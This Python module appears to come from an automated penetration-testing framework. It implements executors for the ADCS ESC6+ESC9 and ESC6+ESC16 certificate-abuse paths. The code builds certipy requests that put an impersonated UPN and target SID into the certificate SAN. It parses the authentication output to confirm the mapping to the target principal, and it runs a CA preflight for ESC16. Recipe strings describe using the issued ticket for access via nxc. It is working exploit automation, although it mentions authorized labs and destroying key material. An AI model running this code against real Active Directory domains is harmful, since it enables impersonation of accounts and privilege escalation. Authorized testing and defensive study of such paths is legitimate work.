"""ESC9/ESC16 paired with ESC6: request a SAN SID URL and prove PKINIT mapping.

These are the documented ESC6+ESC9 and ESC6+ESC16 paths for a CA that permits
requester-supplied SANs and omits the SID security extension. A certificate
request alone is not proof. Authentication output must name the requested SAN
URL SID and mapped principal, with no conflicting security-extension SID; the
issued ticket must then authenticate to the target host. The operator supplies
the target SID because the current finding schema does not carry it reliably.
ESC9 was proved against an authorized lab on 2026-11-29. ESC16 additionally requires a
CA-level disabled-SID-extension marker before a request is attempted.
"""
from __future__ import annotations

import json
import re
import tempfile
from pathlib import Path

from ..recommend import ParamSpec, values
from ._adcs_request_common import ADCSRequestExecutor
from .base import StepRecord, redact_argv


_SID = re.compile(r"^S-1-5-21-(?:\d+-){3}\d+$", re.I)
_SAN_SID = re.compile(r"SAN URL SID:\s*['\"]?(S-1-[\d-]+)", re.I)
_MAPPED_PRINCIPAL = re.compile(r"Using principal:\s*['\"]?([^'\"\s]+)", re.I)
_SECURITY_EXTENSION = re.compile(r"Security Extension SID:\s*['\"]?S-1-", re.I)


def _sid_error(value):
    return None if isinstance(value, str) and _SID.fullmatch(value) else "must be a domain account SID"


class _WeakMappingExecutor(ADCSRequestExecutor):
    """Shared request path for an ESC6 SAN plus missing SID extension."""

    def param_specs(self, ctx, finding):
        return super().param_specs(ctx, finding) + [ParamSpec(
            name="target_sid", kind="free",
            description="SID of the principal to impersonate in the SAN URL.",
            recommended=(finding.entity or {}).get("target_sid"),
            rationale="Required to demonstrate the ESC6+missing-extension mapping path.",
            validator=_sid_error,
        )]

    def _requests(self, cfg, v):
        return [("cert_request", v["template"],
                 ["-upn", self._upn(v["impersonate"], cfg.domain),
                  "-sid", v["target_sid"]], v["impersonate"])]

    def _auth_binding_ok(self, output, cfg, v):
        san = _SAN_SID.search(output)
        principal = _MAPPED_PRINCIPAL.search(output)
        return bool(
            san and principal
            and san.group(1).casefold() == v["target_sid"].casefold()
            and principal.group(1).casefold()
            == self._upn(v["impersonate"], cfg.domain).casefold()
            and not _SECURITY_EXTENSION.search(output)
        )


class ADCSESC9Executor(_WeakMappingExecutor):
    technique = "ADCS-ESC9"
    verified_recipe = True
    template_default = ""
    template_description = "Enrollable client-auth template with NoSecurityExtension."
    recipe_ref = ("Lab-verified ADCS-ESC9 + ESC6: certipy req -template <NoSecurityExtension> "
                  "-upn <target> -sid <target SID>; auth must show SAN URL SID and "
                  "mapped target principal; nxc -k proves ticket-backed access; "
                  "destroy issued key material")


class ADCSESC16Executor(_WeakMappingExecutor):
    technique = "ADCS-ESC16"
    verified_recipe = True  # an authorized lab CA-wide fixture proved; stock CA has no ESC16 flag
    template_default = "User"
    template_description = "Client-auth template on a CA with SID extension globally disabled; prefer V2."
    recipe_ref = ("Lab-fixture-verified ADCS-ESC16 + ESC6: certipy req -template <client-auth> "
                  "-upn <target> -sid <target SID>; auth must show SAN URL SID and "
                  "mapped target principal; nxc -k proves ticket-backed access; "
                  "destroy issued key material")

    def steps_preview(self, ctx, finding, params):
        return ["certipy-ad find -json (require CA-wide ESC16 flag)"] + super().steps_preview(
            ctx, finding, params)

    def execute(self, ctx, finding, params):
        """Require the CA-wide ESC16 flag; a V1 template alone is not ESC16."""
        cfg = ctx.config
        v = values(params)
        argv = ["certipy-ad", "find", *self._op_auth_argv(cfg),
                "-dc-ip", cfg.dc_ip, "-target", cfg.dc_ip,
                "-json", "-output", "ca-preflight"]
        if v.get("ldap_scheme"):
            argv += ["-ldap-scheme", v["ldap_scheme"]]
        with tempfile.TemporaryDirectory(prefix="adcs-esc16-") as folder:
            res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=folder)
            try:
                data = json.loads((Path(folder) / "ca-preflight_Certipy.json").read_text())
                authorities = data["Certificate Authorities"].values()
                flag_present = any(
                    isinstance(ca, dict)
                    and ca.get("CA Name", "").casefold() == v["ca"].casefold()
                    and isinstance(ca.get("[!] Vulnerabilities"), dict)
                    and "ESC16" in ca["[!] Vulnerabilities"]
                    for ca in authorities)
            except (OSError, KeyError, TypeError, ValueError):
                flag_present = False
        step = StepRecord(name="ca_esc16_preflight", ok=flag_present,
                          argv_display=redact_argv(argv), returncode=res.returncode)
        if not flag_present:
            return self._artifact(
                [step], {"classifier": "not_required", "op": None},
                {"applied": False, "rollback": {"performed": False,
                                               "method": None, "verified": False}},
                None, False, ["ca_esc16_flag_unconfirmed"])
        artifact = super().execute(ctx, finding, params)
        artifact["steps"].insert(0, step.as_step())
        return artifact
